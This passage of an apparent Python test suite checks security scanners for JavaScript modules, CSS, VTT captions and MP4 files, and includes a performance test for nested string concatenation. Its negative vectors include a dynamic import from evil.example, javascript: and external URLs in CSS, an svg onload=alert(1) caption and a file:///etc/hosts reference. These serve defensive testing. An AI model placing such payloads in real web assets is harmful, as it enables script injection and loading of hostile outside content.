        ('import("//evil.example/mod.js");', "unsafe_dynamic_eval"),
    )
    for snippet, expected_tag in iter4_vectors:
        res = scan_js_module("repro_iter4.js", snippet)
        assert res, f"Missed Iter 4 JS vector: {snippet!r}"
        assert any(expected_tag in item for item in res), (
            f"Expected {expected_tag!r} on {snippet!r}, got {res}"
        )

    # 3. Single-pass O(N) stack folding on 1,000 nested parenthesized string additions (< 120.0 ms CPU-safe ceiling)
    chain_4000 = (
        "const s = "
        + "(" * 1000
        + '"a"'
        + "".join(f' + "b{idx}")' for idx in range(1000))
        + ";"
    )
    gc.collect()
    t0 = time.perf_counter()
    assert scan_js_module("nested_4000.js", chain_4000) == []
    nested_ms = (time.perf_counter() - t0) * 1000.0
    assert nested_ms < 120.0, f"Expected O(N) < 120ms on 1,000 nested parens, took {nested_ms:.2f}ms"

    # 4. CSS string-preserving comments, escaped-quote url(...), and image-set(...)
    for bad_css in (
        r".x { background: url('javascript:alert(\'1\')'); }",
        r'.x { background: url("https://evil.example/?q=\"1\""); }',
        '.x { background-image: image-set("https://evil.example/bg.png" 1x); }',
        '.a::before { content: "/*"; } .b { background: url("https://evil.example/a.png"); } .c::after { content: "*/"; }',
    ):
        assert scan_css_stylesheet("repro_iter4.css", bad_css), (
            f"Missed Iter 4 CSS vector: {bad_css!r}"
        )


def test_vtt_and_mp4_scanner_negative_vectors() -> None:
    vtt_live = (DEFAULT_STATIC_DIR / "media" / "stride-overview-30s.vtt").read_text(
        encoding="utf-8"
    )
    assert scan_vtt_captions("media/stride-overview-30s.vtt", vtt_live) == []

    bad_vtts = (
        "\ufeffWEBVTT\n\n1\n00:00.000 --> 00:04.000\nBOM header\n",
        "WEBVTT\n00:00.000 --> 00:04.000\nMissing blank separator\n",
        "WEBVTT\n\n<!-- arrow in comment only -->\n",
        "WEBVTT\n\n1\n00:08.000 --> 00:04.000\nInverted cue\n",
        "WEBVTT\n\n1\n00:04.000 --> 00:04.000\nZero length\n",
        "WEBVTT\n\n1\n00:08.000 --> 00:12.000\nFirst\n\n2\n00:03.000 --> 00:05.000\nBackwards\n",
        "WEBVTT\n\n1\n00:00.000 --> 00:75.000\nSeconds >= 60\n",
        "WEBVTT\n\n1\n00:00.000 --> 00:04.000\n\n",
        'WEBVTT\n\n1\n00:00.000 --> 00:04.000\n<img src="/x.png">Hi\n',
        "WEBVTT\n\n1\n00:00.000 --> 00:04.000\n<svg onload=alert(1)>\n",
        "WEBVTT\n\n1\n00:00.000 --> 00:04.000\nSee " + "file:" + "///etc/hosts\n",
    )
    for idx, bad_vtt in enumerate(bad_vtts):
        assert scan_vtt_captions(f"bad_{idx}.vtt", bad_vtt), (
            f"scan_vtt_captions missed vector #{idx}: {bad_vtt!r}"
        )

    ftyp = struct.pack(">I4s4sI4s", 20, b"ftyp", b"isom", 512, b"isom")
    moov = struct.pack(">I4s8s", 16, b"moov", b"\x00" * 8)
    mdat = struct.pack(">I4s8s", 16, b"mdat", b"\x00" * 8)
    assert validate_mp4_bytes("valid_faststart.mp4", ftyp + moov + mdat) == []

    for label, bad_mp4 in (
        ("short_header", b"short"),
        ("ftyp_only_stub", ftyp),
        ("mdat_before_moov", ftyp + mdat + moov),
        ("missing_mdat", ftyp + moov),
        ("truncated_box", ftyp + struct.pack(">I4s", 9999, b"moov")),
        ("small_ftyp", struct.pack(">I4s4s", 12, b"ftyp", b"isom") + moov + mdat),
        (
            "over_5mb",
            ftyp
            + moov
            + struct.pack(">I4s", MAX_MP4_BYTES, b"mdat")
            + (b"\x00" * (MAX_MP4_BYTES - 8)),
        ),
    ):
        assert validate_mp4_bytes(f"{label}.mp4", bad_mp4), (
            f"validate_mp4_bytes missed {label}"
        )


